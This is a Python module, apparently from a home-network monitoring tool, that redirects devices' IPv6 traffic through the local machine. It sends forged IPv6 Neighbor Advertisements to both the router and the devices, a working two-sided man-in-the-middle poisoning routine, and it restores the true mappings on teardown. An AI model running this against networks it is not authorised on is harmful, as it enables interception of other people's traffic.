"""IPv6 redirection — the IPv6 analogue of the ARP loop in monitor.py.

ARP only covers IPv4, so on networks with IPv6 (common on Xfinity and Google
Wifi) a device's IPv6 traffic — often big streaming services — goes straight
to the router and never past this machine. This does for IPv6 what Monitor
does for IPv4, using IPv6 Neighbor Discovery instead of ARP:

  * learn the router's link-local address (the IPv6 default gateway) and each
    device's IPv6 addresses (from the OS neighbor cache, refreshed each round);
  * send unsolicited Neighbor Advertisements so the device believes the router
    is at this machine's MAC, and the router believes the device is — exactly
    the two-sided poisoning the ARP loop does;
  * enable IPv6 forwarding (so nothing loses connectivity) and, where the OS
    lets us, stop sending IPv6 redirects;
  * on teardown, advertise the TRUE mappings for several rounds and put both
    sysctls back, just like Monitor._restore_all.

If the network has no IPv6 (no IPv6 default gateway), this does nothing. It is
opt-out with `spoof --no-ipv6`. Like the IPv4 path it only runs on a network
you own; it is signal-safe and fully restored on exit.
"""

from __future__ import annotations

import threading
import time

from scapy.layers.inet6 import (ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, IPv6)
from scapy.layers.l2 import Ether
from scapy.sendrecv import sendp

from . import platform

_BAD_MACS = {"ff:ff:ff:ff:ff:ff", "00:00:00:00:00:00", ""}


class Monitor6:
    """IPv6 ND redirection for the session. Disabled when there's no IPv6."""

    def __init__(self, iface: str, gateway6: str | None, target_macs,
                 our_mac: str, gateway_mac: str | None = None, interval: float = 2.0,
                 neighbors_fn=None):
        self.iface = iface
        self.gateway6 = (gateway6 or "").split("%", 1)[0] or None
        self.target_macs = {m.lower() for m in target_macs if m}
        self.our_mac = (our_mac or "").lower()
        self.gateway_mac = (gateway_mac or "").lower() or None
        self.interval = interval
        self._neighbors_fn = neighbors_fn or platform.ipv6_neighbors
        self.enabled = bool(self.gateway6)
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._prev_forwarding6: str | None = None
        self._prev_redirect6: str | None = None
        self._seen: dict[str, str] = {}      # device IPv6 address -> device MAC

    # -- lifecycle ---------------------------------------------------------
    def start(self) -> None:
        """Turn on IPv6 forwarding and begin advertising. No-op without IPv6."""
        if not self.enabled:
            return
        self._prev_forwarding6 = platform.get_forwarding6()
        if not platform.set_forwarding6("1"):
            # Couldn't enable IPv6 forwarding — redirecting IPv6 would black-hole
            # it. Don't: leave IPv6 going straight to the router (IPv4 capture is
            # unaffected), and stay disabled so teardown changes nothing.
            self.enabled = False
            self._prev_forwarding6 = None
            return
        self._prev_redirect6 = platform.get_redirects6()
        if self._prev_redirect6 is not None and self._prev_redirect6 != "0":
            platform.set_redirects6("0")   # best effort; capture still works without
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()

    def teardown(self) -> None:
        """Restore the network's IPv6 view and both sysctls. Idempotent."""
        self._stop.set()
        if self.enabled and self.gateway_mac:
            self._restore_all()
        if self._prev_forwarding6 is not None:
            platform.set_forwarding6(self._prev_forwarding6)
            self._prev_forwarding6 = None
        if self._prev_redirect6 is not None:
            platform.set_redirects6(self._prev_redirect6)
            self._prev_redirect6 = None

    # -- internals ---------------------------------------------------------
    def _refresh_neighbors(self) -> dict:
        """Current {device IPv6 -> MAC} for our targets, from the OS cache."""
        for addr, mac in self._neighbors_fn(self.iface):
            mac = (mac or "").lower()
            if mac in _BAD_MACS or mac == self.our_mac or mac == self.gateway_mac:
                continue
            if self.target_macs and mac not in self.target_macs:
                continue
            if addr and not addr.startswith("ff"):   # skip multicast
                self._seen[addr] = mac
        return dict(self._seen)

    def _na(self, eth_dst, ip_src, ip_dst, tgt, lladdr, router) -> None:
        try:
            sendp(Ether(dst=eth_dst, src=self.our_mac) /
                  IPv6(src=ip_src, dst=ip_dst) /
                  ICMPv6ND_NA(tgt=tgt, R=1 if router else 0, S=0, O=1) /
                  ICMPv6NDOptDstLLAddr(lladdr=lladdr),
                  iface=self.iface, verbose=False)
        except Exception:
            # A transient send error (Wi-Fi blip) must not kill the loop.
            pass

    def _loop(self) -> None:
        while not self._stop.is_set():
            devices = self._refresh_neighbors()
            for dev6, dev_mac in devices.items():
                # Tell the device: "the router is at my MAC."
                self._na(dev_mac, self.gateway6, dev6, self.gateway6, self.our_mac, router=True)
                # Tell the router: "that device is at my MAC."
                if self.gateway_mac:
                    self._na(self.gateway_mac, dev6, self.gateway6, dev6, self.our_mac,
                             router=False)
            self._stop.wait(self.interval)

    def _restore_all(self, rounds: int = 4) -> None:
        """Advertise the TRUE link-layer addresses for every device, repeatedly."""
        devices = dict(self._seen)
        for i in range(rounds):
            for dev6, dev_mac in devices.items():
                # Device: the router really is at the router's MAC.
                self._na(dev_mac, self.gateway6, dev6, self.gateway6, self.gateway_mac,
                         router=True)
                # Router: the device really is at the device's MAC.
                if self.gateway_mac:
                    self._na(self.gateway_mac, dev6, self.gateway6, dev6, dev_mac,
                             router=False)
            if i < rounds - 1:
                time.sleep(0.25)
